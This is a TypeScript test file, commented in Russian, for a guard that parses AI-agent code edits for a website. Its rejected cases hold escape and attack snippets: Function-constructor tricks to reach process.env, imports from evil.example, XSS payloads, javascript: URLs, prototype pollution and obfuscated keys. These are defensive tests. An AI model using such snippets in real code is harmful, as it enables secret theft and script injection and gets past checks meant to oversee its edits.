/**
 * T-117 PR-4c: сторож содержимого правок агента — разбор кода (TypeScript
 * compiler API) вместо регэкспов. Обходы независимого читателя PR-4b, ReDoS,
 * кандидаты из 4b (строковые таймеры, import() с data:/http(s):, импорты
 * агентов/админки/почты/броней, .md) и ложные отказы на обычный текст и JSX.
 */
import { afterEach, describe, expect, it } from 'vitest';
import {
  MAX_GUARD_CHARS,
  __setTypescriptForTests,
  forbiddenImportReason,
  judgeAgentContent,
} from '../../lib/agents/execution/code-change-content';

const PAGE = 'app/about/page.tsx';
const CLIENT = 'components/homepage/Hero.tsx';
const tail = '\nexport default function P() { return null; }';
const verdict = (text: string, path = PAGE) => judgeAgentContent(path, text);
const bad = (text: string, path = PAGE) => verdict(text, path).ok === false;
const good = (text: string, path = PAGE) => verdict(text, path).ok === true;

describe('PR-4c. Обходы читателя PR-4b — каждый получает отказ', () => {
  it.each([
    // 1. регэксп-литерал с кавычкой + строка "/*" сбивали вырезание комментариев
    `const r = /'/; const s = "/*"; import { pool } from /* x */ '@/lib/db-pool';`,
    `const r = /"/; const s = '/*'; import { pool } from /* x */ '@/lib/db-pool';`,
    "const r = /`/; const s = '/*'; import { pool } from '@/lib/db-pool'; // */",
  ])('1. регэксп-литерал не прячет импорт: %s', (src) => {
    const v = verdict(src + tail);
    expect(v.ok, src).toBe(false);
    expect(v.ok === false && v.reason).toMatch(/lib\/db-pool/);
  });

  it.each([
    "(() => 0).constructor('return glo'+'balThis.pro'+'cess')();",
    "[].constructor.constructor('return process')();",
    "const F = (async () => {}).constructor;",
    "const F = (function* () {}).constructor;",
    "const C = ''.constructor.constructor;",
    "const f = (() => 0)['constructor'];",
    "const f = (() => 0)['constr' + 'uctor'];",
    "const f = (() => 0)[`constr${'uctor'}`];",
    "const f = (() => 0)[['constr', 'uctor'].join('')];",
    "const k = 'constr' + 'uctor'; const f = (() => 0)[k];",
    "let k = 'constructor'; const f = (() => 0)[k];",
    "const { constructor: F } = () => 0;",
    "const { ['constr' + 'uctor']: F } = () => 0;",
    "const { constructor } = () => 0;",
    "let F; ({ constructor: F } = () => 0);",
    "const d = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(() => 0), 'constructor');",
    "const ds = Object.getOwnPropertyDescriptors(Object.getPrototypeOf(() => 0));",
    "const p = (() => 0).__proto__;",
    "const n = String.fromCharCode(99, 111);",
    "const n = String['fromCharCode'](99, 111);",
  ])('2. путь к Function через .constructor и родственники: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "const [g] = [globalThis]; g['pro'+'cess'];",
    'const g = globalThis as any; foo(g);',
    "(globalThis as any)['pro' + 'cess'];",
    'const o = { ...globalThis };',
    "self['pro'+'cess'];",
    "window['pro'+'cess'];",
    "global['pro'+'cess'];",
    "globalThis[k];",
    "Reflect.get(...[globalThis, 'pro'+'cess']);",
    "Reflect.get(window, 'x');",
    'foo(globalThis);',
    'const o = { g: globalThis };',
    'const o = { globalThis };',
    'const g = (0, globalThis);',
    'const g = cond ? globalThis : null;',
    'const g = globalThis!; g.setTimeout(() => 0);',
    'const g = globalThis.globalThis;',
    'const g = window.window;',
    'const g = window.self;',
    'const t = window.top;',
    "const p = globalThis.process;",
    "const p = globalThis['process'];",
    "const p = window.eval('1');",
    "const p = document.defaultView;",
    "const d = document['def' + 'aultView'];",
    "const doc = window.document; doc.write('<b>');",
    "document.write('<script>');",
    "window.document.write('x');",
  ])('3. globalThis/self/window/global как значение или с вычисляемым ключом: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "const x = eval('1');",
    "const x = (0, eval)('1');",
    "const x = new Function('return process')();",
    "const x = Function('return 1')();",
    'const F = Function;',
    "const x = \\u0065val('1');",
    "const x = \\u{46}unction('return 1')();",
    "const r = require('fs');",
    "const r = require;",
    "const m = module;",
    "const w = __webpack_require__;",
  ])('eval / Function / require и родня: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    'const k = process.env.JWT_SECRET;',
    'const k = process.env;',
    'const k = process;',
    'const k = typeof process;',
    "const k = process['env'].NEXT_PUBLIC_X;",
    'const k = process.env["NEXT_PUBLIC_X"];',
    'const k = process?.env.NEXT_PUBLIC_X;',
    'const k = process.env?.NEXT_PUBLIC_X;',
    'const k = process . env . NEXT_PUBLIC_X;',
    'const k = process.env./* x */NEXT_PUBLIC_X;',
    'process.env.NEXT_PUBLIC_X = "x";',
    'delete process.env.NEXT_PUBLIC_X;',
    'const { env } = process;',
    'const k = { ...process.env };',
    'const k = process.cwd();',
    'const k = pr\\u006fcess.env.SECRET;',
    'const e = import.meta.env.NEXT_PUBLIC_X;',
    'const u = import.meta.url;',
    'function f(process: any) { return process; }',
  ])('process: любое упоминание, кроме ровно process.env.NEXT_PUBLIC_*: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "setTimeout('alert(1)', 10);",
    "setInterval(`fetch('/x')`, 10);",
    "setTimeout('a' + b, 10);",
    "window.setTimeout('x()', 1);",
    "globalThis.setInterval('x()', 1);",
    "const code = 'x()'; setTimeout(code, 1);",
    "setTimeout(String(x), 1);",
    "setImmediate('x()');",
  ])('строковый setTimeout/setInterval: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "const m = await import('data:text/javascript,export default 1');",
    "const m = await import('https://evil.example/x.js');",
    "const m = await import('http://evil.example/x.js');",
    "const m = await import('//evil.example/x.js');",
    "const m = await import(`data:text/javascript,${code}`);",
    'const m = await import(url);',
    "const m = await import('@/lib/' + name);",
    'const m = await import();',
    "import x from 'https://evil.example/x.js';",
    "import x from 'data:text/javascript,1';",
    "import x = require('fs');",
    "import fs from 'node:fs';",
    "import cp from 'child_process';",
    "import axios from 'axios';",
    "import { x } from 'next/dist/server/x';",
    "import { x } from 'leaflet/../../x';",
    "type T = typeof import('@/lib/db-pool');",
  ])('import(): только литерал из белого списка: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "import { run } from '@/lib/agents/kernel/kernel';",
    "import { x } from '@/lib/agent/vedar-skill';",
    "import { x } from '@/lib/admin/kamchatka-date';",
    "import { send } from '@/lib/email';",
    "import { x } from '@/lib/bookings/x';",
    "import { x } from '@/lib/booking/request-prefill';",
    "import { x } from '@/lib/ai/providers';",
    "import { x } from '@/lib/notifications/telegram';",
    "import { x } from '../../lib/agents/x';",
    "import { x } from 'lib/admin/x';",
    "export { x } from '@/lib/email';",
    "import { x } from '@/scripts/x';",
    "import { x } from '@/migrations/x';",
    "import { x } from '@/.env';",
  ])('импорты агентов, админки, почты, броней и незнакомых корней: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "export default function P() { return <script>{'alert(1)'}</script>; }",
    "export default function P() { return <script dangerouslySetInnerHTML={{ __html: x }} />; }",
    "export default function P() { return <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: x }} />; }",
    "export default function P() { return <div dangerouslySetInnerHTML={{ __html: userHtml }} />; }",
    "export default function P() { return <iframe src=\"https://evil.example\" />; }",
    "export default function P() { return <a href=\"javascript:alert(1)\">x</a>; }",
    "export default function P() { return <a href={'javascript:alert(1)'}>x</a>; }",
    "export default function P() { return <div onClick=\"alert(1)\" />; }",
    "export default function P() { el.innerHTML = '<img onerror=x>'; return null; }",
    "export default function P() { el.insertAdjacentHTML('beforeend', x); return null; }",
    "export default function P() { const w = new Worker(url); return null; }",
    "export default function P() { const j = jsonLdHtml(x); return <div dangerouslySetInnerHTML={{ __html: jsonLdHtml(x) }} />; }\nfunction jsonLdHtml(x: unknown) { return String(x); }",
  ])('XSS-стоки в JSX и DOM: %s', (src) => {
    expect(bad(src), src).toBe(true);
  });

  it('«use server» через экранирование — и в разборе, и в тексте', () => {
    expect(bad("'use\\u0020server';\nexport async function a() {}")).toBe(true);
    expect(bad("export async function a() { 'use server'; }")).toBe(true);
  });

  it('ошибка разбора — отказ; MDX — отказ; слишком большой вход — отказ', () => {
    const r = verdict('export default function P( { return <div>; }');
    expect(r.ok).toBe(false);
    expect(r.ok === false && r.reason).toMatch(/не разбирается/);
    expect(bad('# Заголовок\n\nтекст', 'content/places-update/x.mdx')).toBe(true);
    const big = 'const a = 1;\n'.repeat(Math.ceil(MAX_GUARD_CHARS / 13) + 10);
    const v = verdict(big);
    expect(v.ok === false && v.reason).toMatch(/больше/);
  });

  describe('fail-closed: нет парсера — отказ, а не пропуск и не падение', () => {
    afterEach(() => __setTypescriptForTests(undefined));
    it('typescript не загрузился', () => {
      __setTypescriptForTests(null);
      const v = verdict("import Link from 'next/link';" + tail);
      expect(v.ok).toBe(false);
      expect(v.ok === false && v.reason).toMatch(/парсер/);
    });
  });

  it.each([
    ['content/places-update/a.md', '<script>alert(1)</script>'],
    ['content/places-update/a.md', '<img src=x onerror=alert(1)>'],
    ['content/places-update/a.md', '[x](javascript:alert(1))'],
    ['content/places-update/a.txt', '<iframe src="https://evil.example"></iframe>'],
    ['app/about/page.module.css', '.a { background: url(javascript:alert(1)) }'],
    ['app/about/page.module.css', "@import url('https://evil.example/x.css');"],
    ['app/about/page.module.css', '.a { width: expression(alert(1)) }'],
  ])('опасная разметка в тексте и стилях: %s', (path, text) => {
    expect(bad(text, path), text).toBe(true);
  });
});

describe('PR-4c. ReDoS: проверка укладывается в 1 с на злом входе', () => {
  const cases: [string, string][] = [
    ['{env ×2000 (читатель)', '{env '.repeat(2000)],
    ['{env ×20000', '{env '.repeat(20000)],
    ['{env ×20000 = process', '{env '.repeat(20000) + '} = process'],
    ['кавычка + пробелы', '"' + ' '.repeat(100_000)],
    ['обратные косые', '\\'.repeat(100_000)],
    ['/* без конца', '/*'.repeat(50_000)],
    ['кавычки без конца', "'".repeat(100_000)],
    ['import( без конца', 'import('.repeat(15_000)],
    ['require( без конца', 'require( '.repeat(12_000)],
    ['глубокая вложенность', '('.repeat(30_000) + ')'.repeat(30_000)],
    ['use server почти', "'use ".repeat(20_000)],
    ['process. много', 'process.'.repeat(14_000)],
    ['globalThis[ много', 'globalThis['.repeat(10_000)],
    ['\\u много', '\\u0'.repeat(30_000)],
  ];
  it.each(cases)('%s', (_name, text) => {
    for (const path of [PAGE, 'content/places-update/a.md', 'app/about/page.module.css']) {
      const t0 = performance.now();
      const v = judgeAgentContent(path, text.slice(0, MAX_GUARD_CHARS));
      const ms = performance.now() - t0;
      expect(ms, `${path}: ${ms.toFixed(0)} мс`).toBeLessThan(1000);
      if (path === PAGE) expect(v.ok, 'мусор как код — отказ').toBe(false);
    }
  });
});

describe('PR-4c. Ложные отказы: обычный текст, JSX, типы и UI-код проходят', () => {
  it.each([
    // слова eval / Function / process / constructor в JSX-тексте и атрибутах
    'export default function P() { return <p>Функция eval и Function, process, constructor, globalThis, window.</p>; }',
    'export default function P() { return <p title="eval process Function constructor">Процесс (process) записи</p>; }',
    'export default function P() { return <input name="process" placeholder="constructor" />; }',
    "export default function P() { return <p>{'Как устроен процесс бронирования'}</p>; }",
    "export default function P() { const steps = ['process', 'eval', 'Function']; return <p>{steps.join(', ')}</p>; }",
    "export default function P() { const label = 'Functionality'; const evaluate = 1; const medieval = 'medieval'; return <p>{label}{evaluate}{medieval}</p>; }",
    // комментарии и строки
    "// eval('1'); process.env.SECRET; import x from '@/lib/db-pool'\nexport default function P() { return null; }",
    "/* new Function('x') */\nexport default function P() { return null; }",
    "const t = 'globalThis[k] и process.env.X — это текст';" + tail,
    "const re = /eval|Function|process/;" + tail,
    // типы
    "type Cb = (f: Function) => void;" + tail,
    'interface S { process: string; eval?: number; constructor: string }' + tail,
    'const o = { processName: 1, evaluation: 2, functionName: 3 };' + tail,
    'class A { process() { return 1; } }' + tail,
    'const a = obj.processSteps; const b = item.evaluation;' + tail,
    // окно браузера по-честному
    "const t = typeof window !== 'undefined';" + tail,
    "const touch = 'ontouchstart' in window;" + tail,
    'const href = window.location.href; window.addEventListener("scroll", () => {});' + tail,
    "const w = window['dataLayer'];" + tail,
    "(window as any).ym?.(1, 'hit');" + tail,
    "(window as unknown as { ym?: () => void }).ym?.();" + tail,
    'const h = globalThis.location?.href;' + tail,
    'const r = el.getBoundingClientRect(); const top = r.top; const y = top + 10;' + tail,
    'function f({ top, left }: { top: number; left: number }) { return top + left; }' + tail,
    // таймеры и импорты по-честному
    'function tick() {}\nsetTimeout(() => setOpen(false), 300); const id = setInterval(tick, 1000);' + tail,
    "const Map = dynamic(() => import('@/components/map/VedarMap'), { ssr: false });\nimport dynamic from 'next/dynamic';" + tail,
    "import Link from 'next/link';\nimport { ArrowRight } from 'lucide-react';\nimport { useState } from 'react';\nimport { Hero } from '@/components/homepage/Hero';\nimport { x } from '../shared/x';\nimport 'leaflet/dist/leaflet.css';" + tail,
    "import { pageMeta } from '@/lib/seo/meta';\nimport { listTours } from '@/lib/tours/list';" + tail,
    // окружение — только публичное
    'const u = process.env.NEXT_PUBLIC_SITE_URL ?? "https://vedarai.ru";' + tail,
    'const u = `${process.env.NEXT_PUBLIC_SITE_URL}/x`;' + tail,
    // JSON-LD
    "import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nexport default function P() { return <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />; }",
    "export default function P() { return <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: JSON.stringify(data).replace(/</g, '\\\\u003c') }} />; }",
    // массивы и индексы
    'for (let i = 0; i < items.length; i++) { const v = items[i]; } const last = items[items.length - 1]; const c = COLORS[0];' + tail,
  ])('проходит: %s', (src) => {
    const v = verdict(src);
    expect(v, src).toEqual({ ok: true });
    expect(judgeAgentContent(CLIENT, src), src).toEqual({ ok: true });
  });

  it('тексты и стили без опасной разметки проходят', () => {
    expect(good('# Вулканы\n\nПроцесс (process) и функция eval — просто слова. Function.', 'content/places-update/a.md')).toBe(true);
    expect(good('.a { color: var(--fg); background: url(/images/a.webp) }', 'app/about/page.module.css')).toBe(true);
  });

  it('белый список импортов: причины называют корень или пакет', () => {
    expect(forbiddenImportReason('axios', PAGE)).toMatch(/белом списке/);
    expect(forbiddenImportReason('@/scripts/x', PAGE)).toMatch(/корней/);
    expect(forbiddenImportReason('@/lib/agents/x', PAGE)).toMatch(/lib\/agent/);
    expect(forbiddenImportReason('data:text/javascript,1', PAGE)).toMatch(/URL/);
    expect(forbiddenImportReason('next/link', PAGE)).toBeNull();
    expect(forbiddenImportReason('@/components/shared/x', PAGE)).toBeNull();
    expect(forbiddenImportReason('./_Client', 'app/about/page.tsx')).toBeNull();
  });
});

describe('PR-4c. Самопроверка: обходы, найденные при написании сторожа', () => {
  it.each([
    "let F; ({ constructor: F } = () => 0);",
    "const doc = window.document; doc.write('<b>');",
    "const d = document; d.write('x');",
    "const c = document.cookie;",
    "export default function P() { return <div {...{ dangerouslySetInnerHTML: { __html: x } }} />; }",
    "const p = { ['dangerously' + 'SetInnerHTML']: { __html: x } };",
    "const h = { __html: userText };",
    "const h = {}; h['__html'] = x;",
    "const h = Object.fromEntries([['__html', x]]);",
    "const s = document.createElement('script');",
    "const s = document.createElement('scr' + 'ipt');",
    "const s = document.createElement(tag);",
    "const s = React.createElement('scr' + 'ipt', null);",
    "const s = window.document.createElement(tag);",
    "import Script from 'next/script';",
    "export default function P() { return <Script src=\"https://evil.example/x.js\" />; }",
    "export default function P() { return <a href={`javascript:${x}`}>x</a>; }",
    "export default function P() { return <meta httpEquiv=\"refresh\" content=\"0;url=javascript:alert(1)\" />; }",
    "const o = { __proto__: evil };",
    "x?.constructor;",
    "x?.['constructor'];",
  ])('отказ: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    'const o = { [id]: true, [`k-${i}`]: 1 };',
    "const el = document.getElementById('x'); document.body.classList.add('a');",
    "const t = typeof document !== 'undefined';",
    "const d = document.createElement('div');",
    "const i = createElement(activityIcon(t), { className: 'w-12' }); const j = React.createElement(Icon, null);",
  ])('проходит: %s', (src) => {
    expect(verdict(src + tail), src).toEqual({ ok: true });
  });
});

describe('PR-4c, круг 2: обходы второго читателя — несворачиваемый ключ, таймеры, прототип', () => {
  const T = '\nexport default function P() { return null; }';
  it.each([
    // 1. RCE через несворачиваемый ключ на обычном объекте
    "const k = atob('Y29uc3RydWN0b3I='); const F = (() => 0)[k]; F('return process.env')();",
    "const k = ['rotcurtsnoc'].join('').split('').reverse().join(''); const F = (() => 0)[k]; F('x')();",
    "const F = (() => 0)[decodeURIComponent('%63onstructor')]; F('x')();",
    "const f = (() => 0)[atob('Y29uc3RydWN0b3I=')]('return 1');",
    "function g(k: string) { return (() => 0)[k]; }",
    "const F = (() => 0)[k]; const G = F; G('x');",
    "const o = { F: (() => 0)[k] };",
    "use((() => 0)[k]);",
    "const a = [(() => 0)[k]];",
    "const { call } = (() => 0)[k]; call('x');",
    "const x = (() => 0)[k].call(null, 'x');",
    "const x = (() => 0)[k][j]('x');",
    // тень: внешняя константа безопасна, внутренняя — нет
    "const k = 'a'; function f() { const k = atob('Y29uc3RydWN0b3I='); return (() => 0)[k]('x'); }",
    "const k = 'a'; function f(k: string) { return (() => 0)[k]('x'); }",
    // 2. XSS через несворачиваемый ключ
    "const r = document.getElementById('x')!; r[atob('aW5uZXJIVE1M')] = '<img src=x onerror=alert(1)>';",
    "el[decodeURIComponent('insertAdjacentHTML')]('beforeend', h);",
    "const m = el[k]; m('beforeend', h);",
    // 4. прототип: запись по несворачиваемому ключу
    "o[k] = { polluted: 1 };",
    "o[k].x = 1;",
    "delete o[k];",
    "o[k]++;",
    "Object.assign(o[k], { x: 1 });",
    "const p = Object.prototype;",
    "const p = Array.prototype.slice;",
    // таблица-литерал: значение уходит в функцию или вызывается — нельзя
    "const T = { a: 1 }; use(T[k]);",
    "const T = { a: 1 }; T[k]('x');",
    "const T = { a: 1 }; const v = T[k]; v.assign(T[j], { x: 1 });",
    "const T = { a: 1 }; T[k] = 2;",
    // hasOwn: только простые имена, ровно та же пара
    "Object.hasOwn(T, k) ? T[j]('x') : null;",
    "(Object.hasOwn(o.t, k) ? o.t[k] : null)('x');",
    "(Object.hasOwn(T, o.k) ? T[o.k] : null)('x');",
    "const Object = { hasOwn: () => true }; Object.hasOwn(T, k) ? T[k]('x') : null;",
    // счётчик цикла: только let, число, ++ и без переприсваивания
    "for (let i = 0; i < 3; i++) { i = 'constructor' as any; f[i]('x'); }",
    "for (let i = 0; i < 3; i++) { const g = (i: string) => f[i]('x'); }",
    "for (var i = 0; i < 3; i++) { f[i]('x'); }",
    "for (let i = s; i < 3; i++) { f[i]('x'); }",
    "for (let i = 0; i < 3; i = next(i)) { f[i]('x'); }",
    // 3. таймеры: только функция или стрелка
    "setTimeout(atob('YWxlcnQoMSk='), 0);",
    "setInterval(decodeURIComponent('x'), 10);",
    "setTimeout(handler, 10);",
    "setTimeout(props.onDone, 10);",
    "setTimeout(fns[k], 10);",
    "setTimeout(fn.bind(null), 10);",
    "const resolve = 'x()'; new Promise((r) => r(1)); setTimeout(resolve, 10);",
    "new Function('return 1');",
    // псевдоним window: только чтение
    "const w = window; w.setTimeout(() => 0);",
    "const w = window; w.location.href = 'https://evil.example';",
    "const w = window; w.location.reload();",
    "const w = window; w.localStorage.x++;",
    "const w = window; foo(w);",
    "const w = window; w[k];",
    "const w = window; w.document.write('x');",
    "const w = window; const d = w.document; d.write('x');",
    "const w = window; w.eval('1');",
    "const w = window; function f() { const w = globalThis; return w; }",
    "let w = window;",
  ])('отказ: %s', (src) => {
    expect(bad(src + T), src).toBe(true);
  });

  it.each([
    // чтение по неизвестному ключу в безвредное место
    "const LABELS = { a: 'А', b: 'Б' };\nexport default function P({ k }: { k: string }) { return <span title={LABELS[k]}>{LABELS[k] ?? '—'}</span>; }",
    "const COLORS = { a: '#000' };\nexport default function P({ k }: { k: string }) { const c = COLORS[k]; return <div style={{}} className={c}>{`Цвет ${c}`}</div>; }",
    "const ICONS = { a: A, b: B };\nexport default function P({ k }: { k: string }) { const Icon = ICONS[k]; return <Card key={k}><Icon className=\"w-4\" /></Card>; }\nfunction A() { return null; } function B() { return null; }",
    "export default function P({ m, k }: { m: Record<string, string>; k: string }) { return <p>{m[k]}</p>; }",
    "export default function P({ m, k }: { m: Record<string, number>; k: string }) { return m[k] > 3 ? <b>!</b> : null; }",
    "export default function P({ m, k }: { m: Record<string, string>; k: string }) { if (m[k]) return <i>{String(m[k])}</i>; return null; }",
    // Object.hasOwn — значение можно отдавать дальше
    "export default function P({ m, k }: { m: Record<string, () => void>; k: string }) { const f = Object.hasOwn(m, k) ? m[k] : null; f?.(); return null; }",
    "export default function P({ m, k }: { m: Record<string, string>; k: string }) { use(Object.hasOwn(m, k) && m[k]); return null; }",
    // числовые индексы
    "export default function P({ a }: { a: string[] }) { const out = []; for (let i = 0; i < a.length; i++) out.push(a[i]); return <p>{out.join(',')}</p>; }",
    "export default function P({ a }: { a: string[] }) { for (let i = a.length - 1; i >= 0; i -= 1) use(a[i]); return <p>{a[a.length - 1]}</p>; }",
    "export default function P({ a, n }: { a: string[]; n: number }) { return <p>{a[n - 1]}{a[Math.floor(n / 2)]}{a[Number(n)]}{a[+n]}</p>; }",
    // таймеры с функцией
    "export default function P() { setTimeout(() => {}, 1); setTimeout(function () {}, 1); return null; }",
    "function tick() {}\nconst later = () => {};\nexport default function P() { setInterval(tick, 1000); setTimeout(later, 5); return null; }",
    "const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));\nexport default function P() { return null; }",
    // псевдоним window для чтения
    "export default function P() { const w = window as unknown as { innerWidth: number }; const width = w.innerWidth; return <p>{width}{typeof w}</p>; }",
    "export default function P() { const d = document; const t = d.title; return <p>{t}</p>; }",
    // обычный JSX и код
    "export default function P({ items }: { items: { id: string; name: string }[] }) { return <ul>{items.map((it, i) => <li key={it.id}>{i + 1}. {it.name}</li>)}</ul>; }",
    "const o = { [`k-${1}`]: 1, a: [1, 2][0] };\nexport default function P() { return <p>{o.a}</p>; }",
  ])('проходит: %s', (src) => {
    expect(verdict(src), src).toEqual({ ok: true });
  });

  it('next.config.js держит typescript внешним пакетом и в трассировке маршрутов исполнителя', async () => {
    const { createRequire } = await import('node:module');
    const req = createRequire(import.meta.url);
    const cfg = req('../../next.config.js') as { serverExternalPackages?: string[]; outputFileTracingIncludes?: Record<string, string[]> };
    expect(cfg.serverExternalPackages).toContain('typescript');
    for (const route of ['/api/cron/kernel-worker', '/api/admin/execute-all']) {
      expect(cfg.outputFileTracingIncludes?.[route]).toContain('./node_modules/typescript/lib/typescript.js');
    }
  });
});

describe('PR-4c, круг 3: ключи литерала объекта, Object.assign, глубина, группировка', () => {
  const T = '\nexport default function P() { return null; }';
  it.each([
    // DOM-XSS через Object.assign и ключ литерала
    "Object.assign(el, { innerHTML: '<b>x</b>' });",
    "Object.assign(el, { outerHTML: '<b>x</b>' });",
    "Object.assign(el, { srcdoc: '<b>x</b>' });",
    "Object.assign(el, { insertAdjacentHTML: 'x' });",
    "const o = { innerHTML: '<b>x</b>' }; Object.assign(el, o);",
    "const o = { outerHTML: '<b>x</b>' }; Object.assign(el, o);",
    "const o = { [atob('aW5uZXJIVE1M')]: '<b>' }; Object.assign(el, o);",
    "Object.assign(el, { [atob('aW5uZXJIVE1M')]: '<b>' });",
    "Object.assign(r.current, { innerHTML: location.hash });",
    "useEffect(() => { Object.assign(r.current, { innerHTML: location.hash }); }, []);",
    // шорткат и строковый ключ
    "const innerHTML = '<b>'; const o = { innerHTML }; Object.assign(el, o);",
    "const o = { 'innerHTML': '<b>' };",
    "const o = { [`inner` + 'HTML']: '<b>' };",
    // копирование неизвестного на чужой объект
    "Object.assign(el, unknown);",
    "Object.assign(el, { ...unknown });",
    "const src = data; Object.assign(el, src);",
    "const fn = Object.assign; fn(el, { className: 'x' });",
    // fromEntries, defineProperty, Reflect, setPrototypeOf
    "Object.fromEntries([[atob('aW5uZXJIVE1M'), '<b>']]);",
    "Object.fromEntries(pairs);",
    "Object.defineProperty(el, 'innerHTML', { value: '<b>' });",
    "Object.defineProperties(el, { innerHTML: { value: '<b>' } });",
    "Object.setPrototypeOf(o, proto);",
    "Reflect.set(el, 'innerHTML', '<b>');",
    "Reflect.defineProperty(el, 'innerHTML', { value: '<b>' });",
    "Object.create({ innerHTML: '<b>' });",
    // JSX spread литерала с несворачиваемым ключом
    "const o = { [atob('aW5uZXJIVE1M')]: '<b>' }; export default function P() { return <div {...o} />; }",
    "export default function P() { return <div {...{ [atob('aW5uZXJIVE1M')]: '<b>' }} />; }",
    // запись в не-свежий объект
    "obj[k] = '<b>';",
    "window[k] = 1;",
    "acc[k] = () => 0;",
    "function tick() {}\nconst acc: Record<string, unknown> = {}; acc[k] = tick;",
    // мешок не той функции / переприсвоен
    "const acc: Record<string, number> = {}; function f() { acc[k] = 1; } export default function P() { return null; }",
    "function f() { let acc: Record<string, number> = {}; acc = other; acc[k] = 1; } export default function P() { return null; }",
  ])('отказ: %s', (src) => {
    expect(bad(src.includes('export default') ? src : src + T), src).toBe(true);
  });

  it.each([
    // reduce и группировка с {[k]: v}
    "export default function P({ items }: { items: { cat: string; n: number }[] }) { const g = items.reduce((acc, it) => ({ ...acc, [it.cat]: it.n }), {} as Record<string, number>); return <p>{Object.keys(g).length}</p>; }",
    "export default function P({ items }: { items: { cat: string }[] }) { const map: Record<string, number> = {}; for (const item of items) { if (item.cat) map[item.cat] = (map[item.cat] ?? 0) + 1; } return <p>{Object.keys(map).length}</p>; }",
    "export default function P({ items }: { items: { cat: string }[] }) { const acc = Object.create(null) as Record<string, number>; for (const it of items) acc[it.cat] = 1; return <p>{acc.x}</p>; }",
    "export default function P({ items }: { items: { cat: string }[] }) { return <p>{items.reduce((acc, it) => { acc[it.cat] = (acc[it.cat] ?? 0) + 1; return acc; }, {} as Record<string, number>).x}</p>; }",
    // style-объект и lookup-карта
    "const LEVEL_COLOR = { 1: '#0a0', 2: '#fa0', 3: '#c00' };\nexport default function P({ n }: { n: 1 | 2 | 3 }) { return <span style={{ backgroundColor: LEVEL_COLOR[n], color: 'var(--text)' }} />; }",
    "const LABELS = { a: 'А', b: 'Б' };\nexport default function P({ k, items }: { k: string; items: { name: string }[] }) { const facts = [{ label: 'Тип', value: LABELS[k] ?? k }]; return <p>{facts[0].value}</p>; }",
    // Object.assign на свежий мешок и на чужой с проверенным литералом
    "export default function P({ a, b }: { a: object; b: object }) { const o = Object.assign({}, a, b); return <p>{Object.keys(o).length}</p>; }",
    "export default function P({ el }: { el: HTMLElement }) { Object.assign(el, { className: 'x', id: 'y' }); return null; }",
    "export default function P() { const o = { className: 'x' }; Object.assign(document.body, o); return null; }",
    "export default function P() { const o = Object.create(null); return <p>{String(o)}</p>; }",
    "export default function P() { const o = Object.fromEntries([['a', 1], ['b', 2]] as const); return <p>{o.a}</p>; }",
    // обычный JSX
    "export default function P({ items }: { items: { id: string }[] }) { return <ul>{items.map((it) => <li key={it.id} style={{ margin: 0 }}>{it.id}</li>)}</ul>; }",
  ])('проходит: %s', (src) => {
    expect(verdict(src), src).toEqual({ ok: true });
  });

  it('свёртка глубже предела — отказ, не падение стека', () => {
    const deep = '(' + '('.repeat(60) + "'x'" + ')'.repeat(60) + ')';
    const src = `const o = { [${deep}]: 1 };\nexport default function P() { return null; }`;
    const v = verdict(src);
    expect(v.ok).toBe(false);
    if (!v.ok) expect(v.reason).toMatch(/свёртка выражения глубже|отказ/);
  });
});
